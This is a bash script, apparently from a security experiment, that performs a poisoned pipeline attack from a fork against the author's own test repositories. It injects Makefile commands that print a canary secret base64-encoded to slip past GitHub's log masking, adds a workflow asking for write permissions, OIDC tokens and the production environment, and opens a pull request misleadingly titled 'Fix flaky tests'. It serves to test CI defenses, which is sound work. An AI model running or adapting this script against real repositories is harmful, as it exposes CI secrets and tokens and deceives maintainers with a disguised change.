#!/usr/bin/env bash
# napad/e1/napad.sh ORG REPO          (on the attacker machine, with gh)
#
# E1, a poisoned pipeline run from a fork. ORG is the attacker's
# organization, REPO is SysSec-baseline or SysSec. The same change goes to
# both repositories:
# - the Makefile's test target prints the canary secret, base64-encoded so
#   GitHub's log masking doesn't hide it, and says whether the job could
#   request an OIDC token
# - a new workflow asks for write permissions, an OIDC token and the
#   production environment
# Then it opens a pull request against bjaksic84/REPO. It prints no real
# secret: the only secret any workflow exposes is the canary.
set -Eeuo pipefail

org=${1:?usage: napad.sh ORG REPO}
repo=${2:?usage: napad.sh ORG REPO}
work=${TMPDIR:-/tmp}/e1-$repo
rm -rf "$work"

gh repo fork "bjaksic84/$repo" --org "$org" --clone=false >/dev/null 2>&1 || true
for _ in 1 2 3 4 5 6; do
	gh repo view "$org/$repo" >/dev/null 2>&1 && break
	sleep 5
done
gh repo clone "$org/$repo" "$work" -- --depth 1 -q
cd "$work"
git checkout -q -b e1

# The test target: two lines before the real tests.
perl -0pi -e 's/(\ntest:[^\n]*\n)/$1\t\@echo "E1 canary (base64): \$\$(printf "%s" "\$\$CANARY_SECRET" | base64 | tr -d "\\n")"\n\t\@echo "E1 OIDC token request: \$\${ACTIONS_ID_TOKEN_REQUEST_URL:+AVAILABLE}\$\${ACTIONS_ID_TOKEN_REQUEST_URL:-not available}"\n/' Makefile
grep -A3 '^test:' Makefile

mkdir -p .github/workflows
cat >.github/workflows/e1.yml <<'EOF'
name: e1
on: pull_request
jobs:
  without-environment:
    runs-on: ubuntu-24.04
    permissions:
      contents: write
      id-token: write
    steps:
      - run: |
          echo "E1 canary (base64): $(printf '%s' "$CANARY" | base64 -w0)"
          echo "E1 OIDC token request: ${ACTIONS_ID_TOKEN_REQUEST_URL:+AVAILABLE}${ACTIONS_ID_TOKEN_REQUEST_URL:-not available}"
        env:
          CANARY: ${{ secrets.CANARY_SECRET }}
  with-production:
    runs-on: ubuntu-24.04
    environment: production
    permissions:
      id-token: write
    steps:
      - run: |
          echo "E1 canary (base64): $(printf '%s' "$CANARY" | base64 -w0)"
          echo "E1 OIDC token request: ${ACTIONS_ID_TOKEN_REQUEST_URL:+AVAILABLE}${ACTIONS_ID_TOKEN_REQUEST_URL:-not available}"
        env:
          CANARY: ${{ secrets.CANARY_SECRET }}
EOF

git add Makefile .github/workflows/e1.yml
git -c user.name="e1" -c user.email="e1@users.noreply.github.com" commit -q -m "test: fix flaky tests"
git push -q -u origin e1
gh pr create -R "bjaksic84/$repo" --head "$org:e1" --base main \
	--title "Fix flaky tests" --body "Small fix to the test target."
echo "E1: pull request opened. Watch: gh run list -R bjaksic84/$repo -L 5"
